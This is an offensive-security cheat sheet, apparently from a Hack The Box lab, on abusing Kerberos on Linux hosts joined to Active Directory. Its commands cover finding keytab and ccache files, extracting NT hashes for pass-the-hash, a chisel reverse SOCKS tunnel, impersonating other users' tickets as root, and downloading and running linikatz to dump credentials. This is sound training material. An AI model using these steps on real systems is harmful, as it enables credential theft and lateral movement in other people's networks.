
| Prerequisites           |
| ----------------------- |
| Access To Linux Machine |

> [!NOTE] Pro Tips
> If you find a keytab, extract the NT hash! And for gods sake if you get root, check the groups of all ccached users and impersonate the highest privileged! If you can't hit the DC then chisel! You can convert ccache to kirbi! If you are root run linikatz!

Later reading:
https://web.archive.org/web/20210624040251/https://www.2daygeek.com/how-to-identify-that-the-linux-server-is-integrated-with-active-directory-ad/

---
# Get Domain Info
```shell-session
realm list
```
If above command fails check if it has winbind or sssd running:
```shell-session
ps -ef | grep -i "winbind\|sssd"
```
# Convert Between Ccache and Kirbi
```shell-session
impacket-ticketConverter krb5cc_647401106_I8I133 julio.kirbi
```

# Tunnelling
If your attack host doesn't have a connection to the `KDC/Domain Controller`, then you can't Domain Controller for name resolution. To use Kerberos, we need to proxy our traffic a host that can reach it with a tool such as [Chisel](https://github.com/jpillora/chisel) and [Proxychains](https://github.com/haad/proxychains) and edit the `/etc/hosts` file to hardcode IP addresses of the domain and the machines we want to attack.
```shell-session
mrhackerlol@htb[/htb]$ cat /etc/hosts

# Host addresses

172.16.1.10 inlanefreight.htb   inlanefreight   dc01.inlanefreight.htb  dc01
172.16.1.5  ms01.inlanefreight.htb  ms01
```

We need to modify our proxychains configuration file to use socks5 and port 1080:
```shell-session
mrhackerlol@htb[/htb]$ cat /etc/proxychains.conf

...SNIP...

[ProxyList]
socks5 127.0.0.1 1080
```
We must download and execute [chisel](https://github.com/jpillora/chisel) on our attack host:
```shell-session
mrhackerlol@htb[/htb]$ wget https://github.com/jpillora/chisel/releases/download/v1.7.7/chisel_1.7.7_linux_amd64.gz
mrhackerlol@htb[/htb]$ gzip -d chisel_1.7.7_linux_amd64.gz
mrhackerlol@htb[/htb]$ mv chisel_* chisel && chmod +x ./chisel
mrhackerlol@htb[/htb]$ sudo ./chisel server --reverse 

2022/10/10 07:26:15 server: Reverse tunneling enabled
2022/10/10 07:26:15 server: Fingerprint 58EulHjQXAOsBRpxk232323sdLHd0r3r2nrdVYoYeVM=
2022/10/10 07:26:15 server: Listening on http://0.0.0.0:8080
```
Connect to target via RDP and execute chisel (located in C:\Tools).
```shell-session
mrhackerlol@htb[/htb]$ xfreerdp /v:10.129.204.23 /u:david /d:inlanefreight.htb /p:Password2 /dynamic-resolution
```
Execute chisel from MS01:
```cmd-session
C:\htb> c:\tools\chisel.exe client 10.10.14.33:8080 R:socks

2022/10/10 06:34:19 client: Connecting to ws://10.10.14.33:8080
2022/10/10 06:34:20 client: Connected (Latency 125.6177ms)
```
# Find Kerberos Tickets
## Keytabs
```shell-session
find / -name *keytab* -ls 2>/dev/null
```
Look for kerberos tickets used in `cron` jobs:
```shell-session
crontab -l
crontab -l | grep -i kinit
```
## ccache
A credential cache or [ccache](https://web.mit.edu/kerberos/krb5-1.12/doc/basic/ccache_def.html) file holds Kerberos credentials while they remain valid and, generally, while the user's session lasts. The path to ccache file is in the `KRB5CCNAME` environment variable.
Check for any with:
```shell-session
env | grep -i krb5
```
`ccache` files are located, by default, at `/tmp`. Look for them there:
```shell-session
ls -la /tmp
ls -la /tmp | grep -i krb5c
```


# Using Kerberos Tickets
> Your main way of authenticating to localhost with obtained kerberos tickers will be with SSH. If you can't hit the DC then you won't be able to auth with kerberos from attack host. If you wanna use ccache files for kerberos attacks from attack host, check out how to tunnel in the tunneling section.
## Keytabs
### Checking Ticket Info
Get ticket info such as user with:
```shell-session
klist -k -t /opt/specialfiles/carlos.keytab 
```
Once user info confirmed, load ticket with:
```shell-session
kinit carlos@INLANEFREIGHT.HTB -k -t /opt/specialfiles/carlos.keytab
```

# Extracting From Kerberos Tickets

> With the NTLM hash, we can perform a Pass the Hash attack. With the AES256 or AES128 hash, we can forge our tickets using Rubeus or attempt to crack the hashes to obtain the plaintext password.

Extract them with:
```shell-session
python3 /opt/keytabextract.py /opt/specialfiles/carlos.keytab 
```

# Root
> You need root for this!
## Impersonate Any Ccache User
Identify ccache files:
```
ls -alh /tmp
```
You can figure out who owns each ccache file by looking at the owner of each file. For each owner find out the group:
```
id <user>
```
Impersonate anyone interesting by doing:
```shell-session
cp /tmp/<ccache> .
export KRB5CCNAME=/root/<ccache>
```
Confirm with:
```
klist
```
## Linikatz
> RUN THIS! It will extract all kerberos and domain related stuff like creds from the box!
```shell-session
wget https://raw.githubusercontent.com/CiscoCXSecurity/linikatz/master/linikatz.sh
/opt/linikatz.sh
```



